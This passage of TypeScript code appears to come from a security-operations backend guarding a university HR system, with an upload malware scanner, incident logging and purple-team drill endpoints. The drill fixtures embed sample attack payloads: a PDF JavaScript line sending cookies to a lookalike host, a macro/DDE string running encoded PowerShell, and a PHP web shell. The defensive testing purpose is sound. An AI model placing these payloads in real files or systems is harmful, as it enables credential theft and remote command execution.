      userAgent: 'Mozilla/5.0 (Insider-Exfil-Script/1.4)',
      defenseAction:
        'DLP Circuit Breaker Tripped (14,500 BVN rows requested vs 50 max policy) + Data Stream Aborted + Session Locked & IP 45.154.255.120 Quarantined',
      onTrigger: () => {
        zeroTrustDeceptionEngine.recordDlpBlock('DLP-POL-01');
      },
    },
  };

  const chosenKey = scenario && scenarios[scenario] ? scenario : 'HONEYPOT_ENV_BACKUP_TRAP';
  const chosen = scenarios[chosenKey];
  chosen.onTrigger();

  const match = heuristicEngine.evaluate({
    method: chosen.method,
    path: chosen.path,
    payload: chosen.payload,
    userAgent: chosen.userAgent,
    clientIp: chosen.ip,
  });

  const geo = await geoIPService.resolve(chosen.ip);
  const incident = {
    id: `inc-ztd-${Date.now()}-${Math.random().toString(36).substr(2, 4)}`,
    system_id: systemId,
    incident_type: match.detected ? match.incidentType : 'HONEYPOT_DECEPTION_TRAP',
    threat_classification: match.detected ? match.threatClassification : 'Zero-Trust / Active Deception Tripwire',
    severity: 'CRITICAL' as const,
    offending_ip: chosen.ip,
    geo_country: geo.country,
    geo_region: geo.region,
    geo_city: geo.city,
    geo_lat: geo.latitude,
    geo_lng: geo.longitude,
    asn: geo.asn,
    isp: geo.isp,
    is_proxy_or_vpn: geo.isProxyOrVpn,
    target_endpoint: chosen.path,
    http_method: chosen.method,
    captured_payload: chosen.payload,
    status: 'UNRESOLVED' as const,
    mitigation_blueprint: match.mitigationBlueprint,
    remediation_summary: match.remediationSummary,
    created_at_wat: getWATFormattedDate(),
  };

  await db.saveIncident(incident);
  realtimeAlertHub.broadcastThreat(incident);
  socEngine.createCaseFromIncident({
    id: incident.id,
    systemId,
    threatClassification: incident.threat_classification,
    severity: 'CRITICAL',
    offendingIp: chosen.ip,
    targetEndpoint: chosen.path,
    capturedPayload: chosen.payload,
  });
  socEngine.blockIp({
    ip: chosen.ip,
    reason: `Zero-Trust / Deception Auto-Quarantine: ${incident.threat_classification}`,
    threatClassification: incident.threat_classification,
    systemId: `${systemId} & THE-WATCH-SOC`,
    blockedBy: 'Zero-Trust, Honeypot & DLP SOAR Engine',
  });

  ingestQueue.enqueue({
    systemId,
    method: chosen.method,
    path: chosen.path,
    statusCode: 403,
    latencyMs: 2,
    clientIp: chosen.ip,
    payloadSnippet: `[BLOCKED_BY_ZERO_TRUST_DECEPTION_DLP] ${chosen.payload}`,
    userAgent: chosen.userAgent,
  });

  res.status(201).json({
    simulated: true,
    scenario: chosenKey,
    incident,
    defenseAction: chosen.defenseAction,
    timestampWat: getWATFormattedDate(),
  });
});

// ─── 11. Zero-Malicious-Code Pre-Upload Staff Document Malware Scanner Gateway ───
async function processUploadScanVerdict(scan: FileScanResult, options?: { quarantineIp?: boolean }) {
  const geo = await geoIPService.resolve(scan.clientIp);
  const locationStr = `${geo.city}, ${geo.country}${geo.asn ? ` (${geo.asn})` : ''}`;

  if (!scan.allowed) {
    const primaryFinding = scan.findings[0];
    const threatClassification = primaryFinding
      ? `Malicious Staff Upload Blocked: ${primaryFinding.description}`
      : `Malicious File Upload Blocked (${scan.fileName})`;
    const findingsSummary = scan.findings
      .map((f) => `[${f.code}] ${f.description} (${f.matchedIndicator})`)
      .join(' | ');

    const incident = {
      id: `inc-malware-upload-${Date.now()}-${Math.random().toString(36).substr(2, 4)}`,
      system_id: scan.systemId,
      incident_type: 'MALICIOUS_FILE_UPLOAD',
      threat_classification: threatClassification.slice(0, 128),
      severity: 'CRITICAL' as const,
      offending_ip: scan.clientIp,
      geo_country: geo.country,
      geo_region: geo.region,
      geo_city: geo.city,
      geo_lat: geo.latitude,
      geo_lng: geo.longitude,
      asn: geo.asn,
      isp: geo.isp,
      is_proxy_or_vpn: geo.isProxyOrVpn,
      target_endpoint: scan.targetEndpoint,
      http_method: 'POST',
      captured_payload: `File="${scan.fileName}" (${scan.sizeBytes}B, SHA256=${scan.sha256.slice(0, 16)}...) | Uploader=${scan.uploaderName} <${scan.uploaderEmail}> (${scan.uploaderRole}) | Findings: ${findingsSummary}`,
      status: 'UNRESOLVED' as const,
      mitigation_blueprint: [
        `# THE WATCH ZERO-MALICIOUS-CODE UPLOAD QUARANTINE`,
        `# File: ${scan.fileName} | SHA-256: ${scan.sha256}`,
        `# Uploader: ${scan.uploaderName} <${scan.uploaderEmail}> (${scan.uploaderRole}) | IP: ${scan.clientIp}`,
        `# Action: Upload rejected (HTTP 403) and temp artifact purged from disk immediately.`,
        `# Signatures Detected: ${findingsSummary}`,
      ].join('\n'),
      remediation_summary: `Blocked malicious file upload "${scan.fileName}" from ${scan.uploaderName} (${scan.uploaderEmail}) on ${scan.systemId}. File was purged before storage and SOC operator alarm triggered.`,
      created_at_wat: scan.scannedAtWat,
    };

    // 1. Save CRITICAL incident, SOUND SOC WAKE-UP ALARM, and alert Admin via Phone/Email failover
    await db.saveIncident(incident);
    realtimeAlertHub.broadcastThreat(incident);
    notificationDispatcher.dispatchIncidentAlert(incident).catch(() => {});

    // 2. Open Tier-3 SOC Case
    socEngine.createCaseFromIncident({
      id: incident.id,
      systemId: scan.systemId,
      threatClassification: incident.threat_classification,
      severity: 'CRITICAL',
      offendingIp: scan.clientIp,
      targetEndpoint: scan.targetEndpoint,
      capturedPayload: incident.captured_payload,
    });

    // 3. Optionally quarantine offending external IP (never lock out whitelisted operator IPs)
    if (options?.quarantineIp && !socEngine.isOperatorWhitelisted(scan.clientIp)) {
      socEngine.blockIp({
        ip: scan.clientIp,
        reason: `Malicious File Upload Blocked (${scan.fileName}): ${primaryFinding?.code || 'MALWARE_DETECTED'}`,
        threatClassification: incident.threat_classification,
        systemId: `${scan.systemId} & THE-WATCH-SOC`,
        blockedBy: 'The Watch Upload Malware Guard',
      });
    }

    // 4. Record Forensic User Audit Log & Wireshark Telemetry Packet
    const auditLog = {
      id: `ual-malup-${Date.now()}-${Math.random().toString(36).substr(2, 4)}`,
      system_id: scan.systemId,
      email: scan.uploaderEmail,
      full_name: scan.uploaderName,
      role: scan.uploaderRole,
      action: 'DOWNLOAD' as const,
      ip_address: scan.clientIp,
      location: locationStr,
      geo_city: geo.city,
      geo_country: geo.country,
      user_agent: 'NOUN-HRMS Upload Malware Guard',
      status: 'BLOCKED' as const,
      details: `[MALICIOUS UPLOAD BLOCKED] File "${scan.fileName}" (${scan.findings.length} threats: ${scan.findings.map((f) => f.code).join(', ')}) rejected on ${scan.targetEndpoint}`,
      created_at_wat: scan.scannedAtWat,
    };
    await db.saveUserAuditLog(auditLog);
    realtimeAlertHub.broadcastAuditLog(auditLog);

    await db.saveTelemetryLog({
      id: `tel-malup-${Date.now()}-${Math.random().toString(36).substr(2, 5)}`,
      system_id: scan.systemId,
      method: 'POST',
      path: scan.targetEndpoint,
      status_code: 403,
      latency_ms: scan.scanDurationMs,
      client_ip: scan.clientIp,
      payload_snippet: `[MALICIOUS_UPLOAD_BLOCKED] ${scan.fileName} | Uploader: ${scan.uploaderEmail} | ${findingsSummary}`.slice(0, 600),
      user_agent: 'NOUN-HRMS Upload Malware Guard',
      headers_json: JSON.stringify({
        verdict: 'MALICIOUS_BLOCKED',
        threatClassification: incident.threat_classification,
        direction: 'INBOUND_REQ',
        protocol: 'HTTPS/TLSv1.3',
        sourcePort: 50000 + Math.floor(Math.random() * 14000),
        destIp: `10.20.1.55 (${scan.systemId})`,
        destPort: 443,
        lengthBytes: scan.sizeBytes,
      }),
    });

    return { incident };
  }

  // Clean file: record verified-clean audit packet in Wireshark stream
  await db.saveTelemetryLog({
    id: `tel-clnup-${Date.now()}-${Math.random().toString(36).substr(2, 5)}`,
    system_id: scan.systemId,
    method: 'POST',
    path: scan.targetEndpoint,
    status_code: 200,
    latency_ms: scan.scanDurationMs,
    client_ip: scan.clientIp,
    payload_snippet: `[UPLOAD_VERIFIED_CLEAN] ${scan.fileName} (${scan.sizeBytes}B, SHA256=${scan.sha256.slice(0, 12)}) by ${scan.uploaderEmail}`,
    user_agent: 'NOUN-HRMS Upload Malware Guard',
    headers_json: JSON.stringify({
      verdict: 'ALLOWED_HEALTHY',
      direction: 'INBOUND_AND_OUTBOUND',
      protocol: 'HTTPS/TLSv1.3',
      sourcePort: 50000 + Math.floor(Math.random() * 14000),
      destIp: `10.20.1.55 (${scan.systemId})`,
      destPort: 443,
      lengthBytes: scan.sizeBytes,
    }),
  });

  return { incident: null };
}

/**
 * POST /api/v1/soc/file-scan
 * Synchronous Zero-Malicious-Code Pre-Upload Scanner called by NOUN-HRMS before allowing ANY staff file upload.
 */
socRouter.post('/file-scan', async (req: Request, res: Response) => {
  try {
    const {
      systemId,
      fileName,
      mimeType,
      contentBase64,
      uploaderEmail,
      uploaderName,
      uploaderRole,
      clientIp,
      targetEndpoint,
      quarantineIp,
    } = req.body || {};

    if (!fileName || !contentBase64) {
      res.status(400).json({
        allowed: false,
        verdict: 'MALICIOUS_BLOCKED',
        error: 'MISSING_FILE_PAYLOAD',
        message: 'fileName and contentBase64 are required for pre-upload malware verification.',
      });
      return;
    }

    // Strip optional Data URI prefix (e.g. "data:application/pdf;base64,...")
    const cleanBase64 = String(contentBase64).replace(/^data:[^;]+;base64,/i, '');
    const buffer = Buffer.from(cleanBase64, 'base64');

    const resolvedIp = String(
      clientIp ||
        (req.headers['x-forwarded-for'] as string)?.split(',')[0] ||
        req.socket?.remoteAddress ||
        '127.0.0.1'
    ).trim();

    const scanResult = fileMalwareScanner.scanBuffer({
      buffer,
      fileName: String(fileName),
      mimeType: String(mimeType || 'application/octet-stream'),
      systemId: db.normalizeSystemId(systemId || 'NOUN-HRMS'),
      uploaderEmail: uploaderEmail ? String(uploaderEmail) : 'staff@noun.edu.ng',
      uploaderName: uploaderName ? String(uploaderName) : 'NOUN HRMS Staff',
      uploaderRole: uploaderRole ? String(uploaderRole) : 'STAFF',
      clientIp: resolvedIp,
      targetEndpoint: targetEndpoint ? String(targetEndpoint) : '/api/documents/upload',
    });

    const { incident } = await processUploadScanVerdict(scanResult, {
      quarantineIp: Boolean(quarantineIp),
    });

    if (!scanResult.allowed) {
      res.status(403).json({
        ...scanResult,
        alarmTriggered: true,
        socNotified: true,
        incidentId: incident?.id,
        message: `UPLOAD BLOCKED BY THE WATCH SOC: Malicious code detected in "${scanResult.fileName}". File rejected and SOC operator alarm triggered.`,
      });
      return;
    }

    res.status(200).json({
      ...scanResult,
      alarmTriggered: false,
      message: `VERIFIED CLEAN: "${scanResult.fileName}" passed zero-malicious-code inspection (${scanResult.scanDurationMs}ms).`,
    });
  } catch (err: any) {
    console.error('[FileMalwareScanner] Scan error:', err?.message);
    // Fail-closed: if scan fails unexpectedly, do not silently allow unverified file
    res.status(500).json({
      allowed: false,
      verdict: 'MALICIOUS_BLOCKED',
      error: 'SCANNER_ENGINE_ERROR',
      message: 'Pre-upload security verification encountered an error. Upload blocked (fail-closed policy).',
    });
  }
});

/**
 * GET /api/v1/soc/file-scans
 * Returns live upload malware scanner metrics, posture, drills, and recent staff upload scan ledger.
 */
socRouter.get('/file-scans', (req: Request, res: Response) => {
  const rawSystem = req.query.systemId ? String(req.query.systemId) : undefined;
  const systemId = rawSystem && rawSystem !== 'ALL' ? db.normalizeSystemId(rawSystem) : undefined;

  res.json({
    posture: {
      enforcementMode: 'FAIL_CLOSED_ZERO_MALICIOUS_CODE',
      hrmsUploadHookStatus: 'GLOBAL_MULTER + BASE64_INTERCEPTOR_ARMED',
      alarmEscalation: 'REALTIME_SOC_SIREN + PHONE_EMAIL_FAILOVER',
      scanLayers: [
        'Extension & Double-Extension Spoof Guard',
        'Binary Magic-Byte & Polyglot Header Verification',
        'PDF /JavaScript, /OpenAction & /Launch Exploit Inspector',
        'Office VBA Macro, DDE Formula & Remote Template Scanner',
        'PHP/ASP/JSP Web-Shell, Reverse-Shell, SVG XSS & EICAR AV Engine',
      ],
    },
    stats: fileMalwareScanner.getSummaryStats(systemId),
    scans: fileMalwareScanner.getScanHistory(systemId, 60),
    drills: [
      {
        id: 'EICAR_TEST_VIRUS',
        title: 'EICAR Antivirus Standard Malware Upload',
        fileName: 'Staff_Leave_Request_EICAR.pdf',
        mitre: 'T1204.002 — Malicious File Upload',
        description:
          'Simulates a staff upload containing the industry-standard EICAR antivirus test string disguised as a PDF. Must block with HTTP 403 and sound the SOC Wake-Up Alarm.',
      },
      {
        id: 'WEAPONIZED_PDF_JS',
        title: 'Weaponized PDF with Embedded /JavaScript & /OpenAction',
        fileName: 'Promotion_Letter_2026.pdf',
        mitre: 'T1059.007 — PDF Embedded JavaScript Auto-Execution',
        description:
          'Simulates a valid %PDF-1.7 document carrying hidden /OpenAction and /JavaScript credential-theft code. Must reject before storage and alert SOC Admin.',
      },
      {
        id: 'OFFICE_VBA_MACRO',
        title: 'Malicious Word/Excel Document with VBA Macro & DDE Cmd',
        fileName: 'Payroll_Adjustment_Sheet.docx',
        mitre: 'T1566.001 / T1221 — Office Macro & DDE Command Execution',
        description:
          'Simulates an Office upload containing vbaProject.bin AutoOpen macro and =CMD| powershell DDE formula injection.',
      },
      {
        id: 'POLYGLOT_PHP_WEBSHELL',
        title: 'Polyglot PHP Web-Shell Disguised as Staff Passport Photo',
        fileName: 'staff_passport.php.jpg',
        mitre: 'T1505.003 — Server Software Component: Web Shell',
        description:
          'Simulates a double-extension image upload embedding <?php system($_GET["cmd"]); ?> backdoor code inside JPEG bytes.',
      },
    ],
    timestampWat: getWATFormattedDate(),
  });
});

/**
 * POST /api/v1/soc/file-scan/simulate
 * Runs safe Purple-Team Malicious Upload Verification Drills and sounds the live SOC alarm.
 */
socRouter.post('/file-scan/simulate', async (req: Request, res: Response) => {
  const { scenario, targetSystem } = req.body || {};
  const systemId = db.normalizeSystemId(targetSystem || 'NOUN-HRMS');

  const drills: Record<
    string,
    {
      fileName: string;
      mimeType: string;
      content: Buffer;
      uploaderEmail: string;
      uploaderName: string;
      uploaderRole: string;
      clientIp: string;
      targetEndpoint: string;
    }
  > = {
    EICAR_TEST_VIRUS: {
      fileName: 'Staff_Leave_Request_EICAR.pdf',
      mimeType: 'application/pdf',
      content: Buffer.from(
        '%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nX5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n%%EOF'
      ),
      uploaderEmail: 'compromised.staff@noun.edu.ng',
      uploaderName: 'Compromised Staff Account (Drill)',
      uploaderRole: 'STAFF',
      clientIp: '197.210.85.144',
      targetEndpoint: '/api/documents/upload',
    },
    WEAPONIZED_PDF_JS: {
      fileName: 'Promotion_Letter_2026.pdf',
      mimeType: 'application/pdf',
      content: Buffer.from(
        '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction << /S /JavaScript /JS (app.launchURL("https://n0un-hrms-login.com/steal?c="+document.cookie)) >> >> endobj\n%%EOF'
      ),
      uploaderEmail: 'registry.clerk@noun.edu.ng',
      uploaderName: 'Registry Upload Account (Drill)',
      uploaderRole: 'REGISTRY_ADMIN',
      clientIp: '185.220.101.66',
      targetEndpoint: '/api/registry/upload',
    },
    OFFICE_VBA_MACRO: {
      fileName: 'Payroll_Adjustment_Sheet.docx',
      mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
      content: Buffer.concat([
        Buffer.from([0x50, 0x4b, 0x03, 0x04]),
        Buffer.from('word/vbaProject.bin AutoOpen() Shell("cmd.exe /c powershell -enc SQBFAFgA") =CMD|\' /C calc\'!A0'),
      ]),
      uploaderEmail: 'bursary.temp@noun.edu.ng',
      uploaderName: 'Bursary Upload Account (Drill)',
      uploaderRole: 'BURSARY',
      clientIp: '91.215.85.77',
      targetEndpoint: '/api/memos/dispatch',
    },
    POLYGLOT_PHP_WEBSHELL: {
      fileName: 'staff_passport.php.jpg',
      mimeType: 'image/jpeg',
      content: Buffer.concat([
        Buffer.from([0xff, 0xd8, 0xff, 0xe0]),
        Buffer.from('JFIF\x00<?php system($_GET["cmd"]); eval(base64_decode($_POST["x"])); ?>'),
      ]),
      uploaderEmail: 'external.applicant@noun.edu.ng',
      uploaderName: 'External Upload Session (Drill)',
      uploaderRole: 'STAFF',
      clientIp: '45.154.255.199',
      targetEndpoint: '/api/registry/files/create',
    },
  };

  const chosenKey = scenario && drills[scenario] ? scenario : 'EICAR_TEST_VIRUS';
  const chosen = drills[chosenKey];

  const scanResult = fileMalwareScanner.scanBuffer({
    buffer: chosen.content,
    fileName: chosen.fileName,
    mimeType: chosen.mimeType,
    systemId,
    uploaderEmail: chosen.uploaderEmail,
    uploaderName: chosen.uploaderName,
    uploaderRole: chosen.uploaderRole,
    clientIp: chosen.clientIp,
    targetEndpoint: chosen.targetEndpoint,
  });

  const { incident } = await processUploadScanVerdict(scanResult, { quarantineIp: false });

  res.status(201).json({
    simulated: true,
    scenario: chosenKey,
    scanResult,
    incident,
    alarmTriggered: !scanResult.allowed,
    timestampWat: getWATFormattedDate(),
  });
});
